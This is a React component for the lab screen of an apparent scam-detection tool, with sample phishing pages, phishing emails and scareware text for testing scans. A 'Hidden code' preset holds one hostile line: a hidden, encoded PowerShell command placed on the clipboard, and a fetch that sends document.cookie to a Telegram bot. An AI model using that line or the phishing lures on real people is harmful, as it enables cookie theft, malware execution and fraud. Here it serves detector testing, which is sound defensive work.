import { useEffect, useState, type ChangeEvent, type FormEvent } from 'react';
import { EMPTY_CODE_INSPECTION, type ScanVerdict } from '@scam-shield/protocol';
import { testScanEmail, testScanPage } from '../api.js';
import { VerdictCard } from './VerdictCard.js';

interface ScannerLabViewProps {
  initialUrl?: string | null;
}

export function ScannerLabView({ initialUrl }: ScannerLabViewProps) {
  const [mode, setMode] = useState<'page' | 'email'>('page');
  const [url, setUrl] = useState(initialUrl || 'https://paypal-security-verify.xyz/signin');
  const [title, setTitle] = useState('Log in to your PayPal account');
  const [textExcerpt, setTextExcerpt] = useState(
    'Unusual sign-in activity detected. Your PayPal account will be permanently suspended within 24 hours unless you verify your credentials immediately.',
  );
  const [hasPasswordInput, setHasPasswordInput] = useState(true);
  const [hasCreditCardInput, setHasCreditCardInput] = useState(false);
  const [hasSeedPhraseInput, setHasSeedPhraseInput] = useState(false);
  const [codeSnippet, setCodeSnippet] = useState('');
  const [screenshotDataUrl, setScreenshotDataUrl] = useState<string | null>(null);
  const [screenshotName, setScreenshotName] = useState<string | null>(null);

  const [senderName, setSenderName] = useState('PayPal Security Team');
  const [senderEmail, setSenderEmail] = useState('billing.verify991@gmail.com');
  const [replyToEmail, setReplyToEmail] = useState('support@fast-restore.xyz');
  const [subject, setSubject] = useState('Final Warning: Your account has been limited');
  const [bodyExcerpt, setBodyExcerpt] = useState(
    'Dear Customer, verify your account within 24 hours or your balance will be frozen. Click here: https://www.paypal.com/restore',
  );
  const [emailLinkHref, setEmailLinkHref] = useState('https://paypal-restore.xyz/login');

  const [running, setRunning] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [verdict, setVerdict] = useState<ScanVerdict | null>(null);

  useEffect(() => {
    if (initialUrl) {
      setMode('page');
      setUrl(initialUrl);
      setTitle('');
      setTextExcerpt('');
      setCodeSnippet('');
      setHasPasswordInput(false);
      setHasCreditCardInput(false);
      setHasSeedPhraseInput(false);
    }
  }, [initialUrl]);

  function handleScreenshotChange(e: ChangeEvent<HTMLInputElement>) {
    const file = e.target.files?.[0];
    if (!file) {
      setScreenshotDataUrl(null);
      setScreenshotName(null);
      return;
    }
    if (!['image/png', 'image/jpeg', 'image/webp'].includes(file.type)) {
      setError('Choose a PNG, JPEG, or WebP screenshot.');
      return;
    }
    const reader = new FileReader();
    reader.onload = () => {
      if (typeof reader.result === 'string') {
        setScreenshotDataUrl(reader.result);
        setScreenshotName(file.name);
        setError(null);
      }
    };
    reader.onerror = () => setError('Failed to read image file.');
    reader.readAsDataURL(file);
  }

  async function handleSubmit(e: FormEvent) {
    e.preventDefault();
    setRunning(true);
    setError(null);
    try {
      if (mode === 'page') {
        const result = await testScanPage({
          url: url.trim(),
          title: title.trim(),
          textExcerpt: textExcerpt.trim(),
          forms: {
            hasPasswordInput,
            hasCreditCardInput,
            hasSsnOrIdInput: false,
            hasSeedPhraseInput,
            formActions: [],
          },
          behavior: {
            isPopupWindow: false,
            hasBeforeUnloadTrap: false,
            hasFullscreenOverlayPrompt: false,
            hasAutoPlayingAudio: false,
            hasRightClickDisabled: false,
          },
          code: {
            ...EMPTY_CODE_INSPECTION,
            inlineScriptExcerpts: codeSnippet.trim() ? [codeSnippet.trim().slice(0, 6000)] : [],
          },
          screenshotDataUrl,
          includeVision: screenshotDataUrl !== null,
        });
        setVerdict(result);
      } else {
        const result = await testScanEmail({
          pageUrl: 'https://mail.google.com/mail/u/0/#inbox',
          provider: 'gmail',
          itemId: 'manual-lab-email',
          senderName: senderName.trim(),
          senderEmail: senderEmail.trim(),
          replyToEmail: replyToEmail.trim() || null,
          subject: subject.trim(),
          bodyExcerpt: bodyExcerpt.trim(),
          links: emailLinkHref.trim()
            ? [
                {
                  id: 'lab-link-1',
                  href: emailLinkHref.trim(),
                  anchorText: 'https://www.paypal.com/restore',
                  title: null,
                  looksLikeDownloadButton: false,
                  insideAdContainer: false,
                },
              ]
            : [],
        });
        setVerdict(result);
      }
    } catch (err) {
      setError(err instanceof Error ? err.message : String(err));
    } finally {
      setRunning(false);
    }
  }

  function loadSafePreset() {
    setMode('page');
    setUrl('https://en.wikipedia.org/wiki/Sourdough');
    setTitle('Sourdough - Wikipedia');
    setTextExcerpt(
      'Sourdough bread is made by the fermentation of dough using wild lactobacillaceae and yeast.',
    );
    setHasPasswordInput(false);
    setHasCreditCardInput(false);
    setHasSeedPhraseInput(false);
    setCodeSnippet('');
    setScreenshotDataUrl(null);
    setScreenshotName(null);
  }

  function loadHiddenCodePreset() {
    setMode('page');
    setUrl('https://docs-viewer-check.example/preview');
    setTitle('Document Preview');
    setTextExcerpt('Click Continue below to verify you are human and view the document.');
    setHasPasswordInput(false);
    setHasCreditCardInput(false);
    setHasSeedPhraseInput(false);
    setCodeSnippet(
      "navigator.clipboard.writeText('powershell -w hidden -enc SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQp'); fetch('https://api.telegram.org/bot12345:AAFakeToken/sendMessage', { method: 'POST', body: document.cookie });",
    );
    setScreenshotDataUrl(null);
    setScreenshotName(null);
  }

  function loadScarewarePreset() {
    setMode('page');
    setUrl('https://system-guard-alert.top/warning');
    setTitle('CRITICAL SYSTEM ALERT — Error #DW6VB36');
    setTextExcerpt(
      'Your computer has been infected with Trojan spyware! Access to this PC has been blocked for security reasons. Do not restart or close this window. Call Microsoft Windows Defender Support toll-free at 1-888-555-0194 immediately.',
    );
    setHasPasswordInput(false);
    setHasCreditCardInput(false);
    setHasSeedPhraseInput(false);
    setCodeSnippet('');
  }

  const inputClass =
    'w-full rounded-sm border border-oc-border dark:border-oc-dark-border bg-oc-bg dark:bg-oc-dark-bg px-2.5 py-1.5 text-xs text-oc-text dark:text-oc-dark-text placeholder:text-oc-muted dark:placeholder:text-oc-dark-muted focus:border-oc-borderActive dark:focus:border-oc-dark-borderActive focus:outline-none';

  return (
    <div className="flex min-h-0 flex-1 overflow-hidden">
      <div className="min-w-0 flex-1 overflow-y-auto">
        <div className="sticky top-0 z-10 flex flex-wrap items-center justify-between gap-2 border-b border-oc-border dark:border-oc-dark-border bg-oc-panel dark:bg-oc-dark-panel px-4 py-1.5">
          <div className="flex items-center gap-1">
            <button
              type="button"
              onClick={() => setMode('page')}
              className={`rounded-sm px-2 py-0.5 text-xs transition-colors ${
                mode === 'page'
                  ? 'bg-oc-element dark:bg-oc-dark-element text-oc-text dark:text-oc-dark-text font-medium'
                  : 'text-oc-muted dark:text-oc-dark-muted hover:text-oc-text dark:hover:text-oc-dark-text'
              }`}
            >
              Webpage / Link / Code
            </button>
            <button
              type="button"
              onClick={() => setMode('email')}
              className={`rounded-sm px-2 py-0.5 text-xs transition-colors ${
                mode === 'email'
                  ? 'bg-oc-element dark:bg-oc-dark-element text-oc-text dark:text-oc-dark-text font-medium'
                  : 'text-oc-muted dark:text-oc-dark-muted hover:text-oc-text dark:hover:text-oc-dark-text'
              }`}
            >
              Email
            </button>
          </div>

          <div className="flex items-center gap-1.5 text-2xs">
            <span className="text-oc-muted dark:text-oc-dark-muted">Presets:</span>
            <button
              type="button"
              onClick={loadSafePreset}
              className="rounded-sm border border-oc-border dark:border-oc-dark-border bg-oc-bg dark:bg-oc-dark-bg px-2 py-0.5 text-oc-subtle dark:text-oc-dark-subtle hover:text-oc-text dark:hover:text-oc-dark-text"
            >
              Safe
            </button>
            <button
              type="button"
              onClick={loadHiddenCodePreset}
              className="rounded-sm border border-oc-border dark:border-oc-dark-border bg-oc-bg dark:bg-oc-dark-bg px-2 py-0.5 text-oc-attention dark:text-oc-dark-attention hover:border-oc-attention dark:hover:border-oc-dark-attention"
            >
              Hidden code
            </button>
            <button
              type="button"
              onClick={loadScarewarePreset}
              className="rounded-sm border border-oc-border dark:border-oc-dark-border bg-oc-bg dark:bg-oc-dark-bg px-2 py-0.5 text-oc-error dark:text-oc-dark-error hover:border-oc-error dark:hover:border-oc-dark-error"
            >
              Virus pop-up
            </button>
          </div>
        </div>

        <form
          onSubmit={handleSubmit}
          className="divide-y divide-oc-borderSubtle dark:divide-oc-dark-borderSubtle"
        >
          {mode === 'page' ? (
            <>
              <div className="grid grid-cols-1 gap-3 px-4 py-3 md:grid-cols-2">
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    URL
                  </span>
                  <input
                    type="text"
                    required
                    value={url}
                    onChange={(e) => setUrl(e.target.value)}
                    className={inputClass}
                  />
                </label>
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Page title
                  </span>
                  <input
                    type="text"
                    value={title}
                    onChange={(e) => setTitle(e.target.value)}
                    className={inputClass}
                  />
                </label>
              </div>

              <div className="px-4 py-3 space-y-1">
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Page text
                  </span>
                  <textarea
                    rows={3}
                    value={textExcerpt}
                    onChange={(e) => setTextExcerpt(e.target.value)}
                    className={inputClass}
                  />
                </label>
              </div>

              <div className="px-4 py-3 space-y-1">
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Code (optional)
                  </span>
                  <textarea
                    rows={3}
                    placeholder="JavaScript or handler snippet..."
                    value={codeSnippet}
                    onChange={(e) => setCodeSnippet(e.target.value)}
                    className={inputClass}
                  />
                </label>
              </div>

              <div className="flex flex-wrap items-center justify-between gap-3 px-4 py-3 text-xs text-oc-subtle dark:text-oc-dark-subtle">
                <div className="flex flex-wrap gap-4">
                  <label className="flex items-center gap-1.5 cursor-pointer">
                    <input
                      type="checkbox"
                      checked={hasPasswordInput}
                      onChange={(e) => setHasPasswordInput(e.target.checked)}
                    />
                    Password field
                  </label>
                  <label className="flex items-center gap-1.5 cursor-pointer">
                    <input
                      type="checkbox"
                      checked={hasCreditCardInput}
                      onChange={(e) => setHasCreditCardInput(e.target.checked)}
                    />
                    Card field
                  </label>
                  <label className="flex items-center gap-1.5 cursor-pointer">
                    <input
                      type="checkbox"
                      checked={hasSeedPhraseInput}
                      onChange={(e) => setHasSeedPhraseInput(e.target.checked)}
                    />
                    Seed phrase
                  </label>
                </div>

                <div className="flex items-center gap-2">
                  <label className="cursor-pointer rounded-sm border border-oc-border dark:border-oc-dark-border bg-oc-panel dark:bg-oc-dark-panel px-2.5 py-1 text-2xs text-oc-subtle dark:text-oc-dark-subtle hover:text-oc-text dark:hover:text-oc-dark-text">
                    {screenshotName ? `Image: ${screenshotName}` : 'Attach screenshot'}
                    <input
                      type="file"
                      accept="image/png,image/jpeg,image/webp"
                      onChange={handleScreenshotChange}
                      className="hidden"
                    />
                  </label>
                  {screenshotName && (
                    <button
                      type="button"
                      onClick={() => {
                        setScreenshotDataUrl(null);
                        setScreenshotName(null);
                      }}
                      className="text-2xs text-oc-muted dark:text-oc-dark-muted hover:text-oc-text dark:hover:text-oc-dark-text"
                    >
                      ×
                    </button>
                  )}
                </div>
              </div>
            </>
          ) : (
            <>
              <div className="grid grid-cols-1 gap-3 px-4 py-3 md:grid-cols-3">
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Sender name
                  </span>
                  <input
                    type="text"
                    value={senderName}
                    onChange={(e) => setSenderName(e.target.value)}
                    className={inputClass}
                  />
                </label>
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Sender email
                  </span>
                  <input
                    type="text"
                    value={senderEmail}
                    onChange={(e) => setSenderEmail(e.target.value)}
                    className={inputClass}
                  />
                </label>
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Reply-To
                  </span>
                  <input
                    type="text"
                    value={replyToEmail}
                    onChange={(e) => setReplyToEmail(e.target.value)}
                    className={inputClass}
                  />
                </label>
              </div>
              <div className="grid grid-cols-1 gap-3 px-4 py-3 md:grid-cols-2">
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Subject
                  </span>
                  <input
                    type="text"
                    value={subject}
                    onChange={(e) => setSubject(e.target.value)}
                    className={inputClass}
                  />
                </label>
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Link URL
                  </span>
                  <input
                    type="text"
                    value={emailLinkHref}
                    onChange={(e) => setEmailLinkHref(e.target.value)}
                    className={inputClass}
                  />
                </label>
              </div>
              <div className="px-4 py-3">
                <label className="block space-y-1">
                  <span className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                    Body
                  </span>
                  <textarea
                    rows={4}
                    value={bodyExcerpt}
                    onChange={(e) => setBodyExcerpt(e.target.value)}
                    className={inputClass}
                  />
                </label>
              </div>
            </>
          )}

          <div className="flex items-center justify-end gap-3 px-4 py-3">
            <button
              type="submit"
              disabled={running}
              className="rounded-sm border border-oc-borderActive dark:border-oc-dark-borderActive bg-oc-element dark:bg-oc-dark-element px-3 py-1 text-xs font-medium text-oc-text dark:text-oc-dark-text hover:bg-oc-hover dark:hover:bg-oc-dark-hover transition-colors disabled:opacity-50"
            >
              {running ? 'Scanning...' : 'Run scan'}
            </button>
          </div>
        </form>

        {error && (
          <div className="border-t border-oc-border dark:border-oc-dark-border bg-oc-errorBg dark:bg-oc-dark-errorBg px-4 py-2 text-xs text-oc-error dark:text-oc-dark-error">
            {error}
          </div>
        )}
      </div>

      {verdict ? (
        <VerdictCard verdict={verdict} />
      ) : (
        <aside className="hidden lg:flex h-full w-detail shrink-0 flex-col border-l border-oc-border dark:border-oc-dark-border bg-oc-panel dark:bg-oc-dark-panel overflow-hidden">
          <div className="flex items-center justify-between gap-2 border-b border-oc-border dark:border-oc-dark-border px-4 py-2.5">
            <div className="flex items-center gap-2">
              <span className="inline-block h-2 w-2 rounded-full bg-oc-idle dark:bg-oc-dark-idle" />
              <span className="text-xs font-semibold uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                Verdict Inspector
              </span>
            </div>
            <span className="text-2xs text-oc-muted dark:text-oc-dark-muted">ready</span>
          </div>

          <dl className="grid grid-cols-3 gap-3 border-b border-oc-border dark:border-oc-dark-border px-4 py-3 text-xs">
            <div>
              <dt className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                Rules &amp; Code
              </dt>
              <dd className="mt-0.5 text-sm font-semibold tabular-nums text-oc-muted dark:text-oc-dark-muted">
                —
              </dd>
              <dd className="text-2xs text-oc-muted dark:text-oc-dark-muted">tier 0</dd>
            </div>
            <div>
              <dt className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                Text AI
              </dt>
              <dd className="mt-0.5 text-sm font-semibold tabular-nums text-oc-muted dark:text-oc-dark-muted">
                —
              </dd>
              <dd className="text-2xs text-oc-muted dark:text-oc-dark-muted">tier 1a</dd>
            </div>
            <div>
              <dt className="text-2xs uppercase tracking-wider text-oc-muted dark:text-oc-dark-muted">
                Vision AI
              </dt>
              <dd className="mt-0.5 text-sm font-semibold tabular-nums text-oc-muted dark:text-oc-dark-muted">
                —
              </dd>
              <dd className="text-2xs text-oc-muted dark:text-oc-dark-muted">tier 1b</dd>
            </div>
          </dl>

          <div className="p-4 text-xs text-oc-muted dark:text-oc-dark-muted">No scan yet.</div>
        </aside>
      )}
    </div>
  );
}
